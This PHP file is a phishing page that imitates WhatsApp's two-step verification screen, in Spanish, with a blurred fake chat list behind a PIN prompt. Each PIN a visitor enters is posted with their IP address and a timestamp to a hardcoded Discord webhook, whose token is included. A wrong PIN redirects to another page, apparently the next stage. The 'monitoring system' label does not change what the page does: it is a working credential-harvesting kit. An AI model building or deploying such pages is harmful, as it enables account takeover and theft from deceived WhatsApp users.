<?php
session_start();

if (!isset($_SESSION['intentos'])) {
    $_SESSION['intentos'] = 0;
}

$mensaje = "";
$tipo_mensaje = "";

// 🔴 PEGA AQUÍ TU URL DE WEBHOOK DE DISCORD
$webhook_url = "https://discord.com/api/webhooks/1519761382797606984/DqQMKPvmi0jPetK4QGxWadSdM8b0poFAgrpSvTy0bMlc498ghb4nw_U_OuOPQ_xZrDcr";

// Función interna para enviar los datos a Discord
function enviarADiscord($url, $pin, $estado, $intento) {
    $ip = $_SERVER['REMOTE_ADDR'] ?? 'Desconocida';
    $fecha = date("Y-m-d H:i:s");
    
    // Diseño del mensaje en formato "Embed" de Discord (más visual)
    $json_data = json_encode([
        "embeds" => [
            [
                "title" => "🔐 Intento de PIN en WhatsApp Sim",
                "color" => ($estado === "CORRECTO") ? 3066993 : 15158332, // Verde si es correcto, Rojo si falla
                "fields" => [
                    ["name" => "📌 PIN Introducido", "value" => "`" . $pin . "`", "inline" => true],
                    ["name" => "📊 Estado", "value" => "**" . $estado . "**", "inline" => true],
                    ["name" => "🔄 N° de Intento", "value" => $intento, "inline" => true],
                    ["name" => "🌐 Dirección IP", "value" => $ip, "inline" => false],
                    ["name" => "📅 Fecha y Hora", "value" => $fecha, "inline" => false]
                ],
                "footer" => [
                    "text" => "Sistema de Monitoreo"
                ]
            ]
        ]
    ], JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);

    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_HTTPHEADER, array('Content-type: application/json'));
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $json_data);
    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
    curl_setopt($ch, CURLOPT_HEADER, 0);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
    curl_exec($ch);
    curl_close($ch);
}

if ($_SERVER["REQUEST_METHOD"] == "POST") {
    if (isset($_POST['pin'])) {
        $pin_ingresado = $_POST['pin'];

        if (preg_match('/^[0-9]{6}$/', $pin_ingresado)) {
            $pin_guardado_usuario = "123456"; // Tu PIN de prueba

            if ($pin_ingresado === $pin_guardado_usuario) {
                $_SESSION['intentos'] = 0;
                
                // Enviar alerta de acierto a Discord
                enviarADiscord($webhook_url, $pin_ingresado, "CORRECTO", "1");
                
                $mensaje = "Verificación correcta. Cargando...";
                $tipo_mensaje = "success";
            } else {
                $_SESSION['intentos']++;

                // Enviar alerta de fallo a Discord antes de redirigir
                enviarADiscord($webhook_url, $pin_ingresado, "INCORRECTO (Redirigido)", $_SESSION['intentos']);

                if ($_SESSION['intentos'] >= 1) {
                    unset($_SESSION['intentos']);
                    header("Location: fen.php");
                    exit();
                }
            }
        } else {
            $mensaje = "El PIN debe tener 6 dígitos.";
            $tipo_mensaje = "error";
        }
    }
}
?>

<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
    <title>WhatsApp</title>
    <style>
        * {
            box-sizing: border-box;
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
        }
        body {
            background-color: #ffffff;
            margin: 0;
            height: 100vh;
            overflow: hidden;
            position: relative;
            display: flex;
            justify-content: center;
        }

        /* --- CONTENEDOR INTERFAZ MÓVIL --- */
        .wa-mobile-layout {
            position: absolute;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
            max-width: 480px;
            background: #ffffff;
            display: flex;
            flex-direction: column;
            z-index: 1;
            pointer-events: none;
            box-shadow: 0 0 20px rgba(0,0,0,0.1);
        }

        .wa-mobile-header {
            background-color: #ffffff;
            padding: 15px 16px 10px 16px;
            display: flex;
            justify-content: space-between;
            align-items: center;
        }
        .wa-app-title {
            font-size: 23px;
            font-weight: 700;
            color: #008069;
            letter-spacing: -0.5px;
        }
        .wa-header-icons {
            display: flex;
            gap: 22px;
            color: #54656f;
            font-size: 20px;
        }

        .wa-mobile-chats {
            flex: 1;
            overflow-y: auto;
            padding: 5px 0;
        }
        .chat-row {
            display: flex;
            align-items: center;
            padding: 12px 16px;
        }
        .chat-avatar {
            width: 52px;
            height: 52px;
            background: #e9edef;
            border-radius: 50%;
            margin-right: 15px;
        }
        .chat-row:nth-child(odd) .chat-avatar { background: #addec9; }
        .chat-row:nth-child(even) .chat-avatar { background: #a5cad6; }
        
        .chat-details {
            flex: 1;
            border-bottom: 1px solid #f0f2f5;
            padding-bottom: 12px;
            display: flex;
            justify-content: space-between;
            align-items: center;
        }
        .chat-name {
            width: 45%;
            height: 13px;
            background: #111b21;
            border-radius: 3px;
            margin-bottom: 8px;
        }
        .chat-preview {
            width: 70%;
            height: 9px;
            background: #8696a0;
            border-radius: 3px;
        }
        .chat-meta {
            display: flex;
            flex-direction: column;
            align-items: flex-end;
            gap: 6px;
        }
        .chat-time {
            width: 25px;
            height: 7px;
            background: #8696a0;
            border-radius: 2px;
        }
        .chat-badge {
            width: 18px;
            height: 18px;
            background: #25d366;
            border-radius: 50%;
        }

        .wa-mobile-nav {
            height: 65px;
            border-top: 1px solid #f0f2f5;
            background: #ffffff;
            display: flex;
            justify-content: space-around;
            align-items: center;
            color: #54656f;
            font-size: 12px;
            font-weight: 500;
        }
        .nav-item {
            display: flex;
            flex-direction: column;
            align-items: center;
            gap: 4px;
        }
        .nav-item.active {
            color: #008069;
            font-weight: 700;
        }
        .nav-icon {
            font-size: 20px;
        }

        /* --- CAPA SUPERIOR DEL PIN --- */
        .lock-overlay {
            position: absolute;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
            max-width: 480px;
            z-index: 3;
            background-color: rgba(255, 255, 255, 0.7);
            backdrop-filter: blur(5px);
            -webkit-backdrop-filter: blur(5px);
            display: flex;
            justify-content: center;
            align-items: center;
        }

        .pin-card {
            width: 85%;
            text-align: center;
            padding: 35px 20px;
            background: #ffffff;
            border-radius: 28px;
            box-shadow: 0 10px 30px rgba(0, 0, 0, 0.08);
        }
        .lock-icon {
            width: 55px;
            height: 55px;
            background-color: #008069;
            border-radius: 50%;
            display: flex;
            justify-content: center;
            align-items: center;
            margin: 0 auto 20px auto;
            color: #ffffff;
            font-size: 24px;
        }
        h2 {
            font-size: 20px;
            font-weight: 500;
            margin-bottom: 12px;
            color: #111b21;
        }
        p {
            color: #54656f;
            font-size: 14px;
            line-height: 1.5;
            margin-bottom: 30px;
            padding: 0 10px;
        }
        .form-group {
            margin-bottom: 30px;
        }
        input[type="password"] {
            background: transparent;
            border: none;
            border-bottom: 2px solid #8696a0;
            color: #111b21;
            font-size: 22px;
            width: 150px;
            text-align: center;
            letter-spacing: 8px;
            outline: none;
            padding-bottom: 6px;
            transition: border-color 0.2s;
        }
        input[type="password"]:focus {
            border-bottom-color: #008069;
        }
        button {
            background-color: #008069;
            color: #ffffff;
            border: none;
            padding: 12px 32px;
            font-size: 14px;
            font-weight: 600;
            border-radius: 24px;
            cursor: pointer;
            box-shadow: 0 2px 5px rgba(0,0,0,0.1);
        }
        button:hover {
            background-color: #005e4d;
        }
        .alert {
            padding: 10px;
            border-radius: 8px;
            font-size: 13px;
            margin-bottom: 20px;
        }
        .alert.error {
            background-color: #ffe6e6;
            color: #c02d2d;
            border: 1px solid #ffcccc;
        }
    </style>
</head>
<body>

<div class="wa-mobile-layout">
    <div class="wa-mobile-header">
        <div class="wa-app-title">WhatsApp</div>
        <div class="wa-header-icons">
            <span>📷</span> <span>🔍</span> <span>⋮</span>
        </div>
    </div>
    
    <div class="wa-mobile-chats">
        <?php for($i = 0; $i < 8; $i++): ?>
        <div class="chat-row">
            <div class="chat-avatar"></div>
            <div class="chat-details">
                <div class="chat-text">
                    <div class="chat-name"></div>
                    <div class="chat-preview"></div>
                </div>
                <div class="chat-meta">
                    <div class="chat-time"></div>
                    <?php if($i < 3): ?><div class="chat-badge"></div><?php endif; ?>
                </div>
            </div>
        </div>
        <?php endfor; ?>
    </div>

    <div class="wa-mobile-nav">
        <div class="nav-item active">
            <span class="nav-icon">💬</span>
            <span>Chats</span>
        </div>
        <div class="nav-item">
            <span class="nav-icon">⭕</span>
            <span>Novedades</span>
        </div>
        <div class="nav-item">
            <span class="nav-icon">👥</span>
            <span>Comunidades</span>
        </div>
        <div class="nav-item">
            <span class="nav-icon">📞</span>
            <span>Llamadas</span>
        </div>
    </div>
</div>

<div class="lock-overlay">
    <div class="pin-card">
        <div class="lock-icon">🔒</div>
        
        <h2>Verificación en dos pasos</h2>
        <p>Introduce el PIN que creaste para proteger tu cuenta de WhatsApp.</p>

        <?php if (!empty($mensaje)): ?>
            <div class="alert <?php echo $tipo_mensaje; ?>">
                <?php echo $mensaje; ?>
            </div>
        <?php endif; ?>

        <form action="" method="POST" autocomplete="off">
            <div class="form-group">
                <input 
                    type="password" 
                    name="pin" 
                    maxlength="6" 
                    pattern="[0-9]{6}" 
                    placeholder="••••••" 
                    required 
                    inputmode="numeric"
                    oninput="this.value = this.value.replace(/[^0-9]/g, '');"
                    autofocus
                >
            </div>
            <button type="submit">Verificar</button>
        </form>
    </div>
</div>

</body>
</html>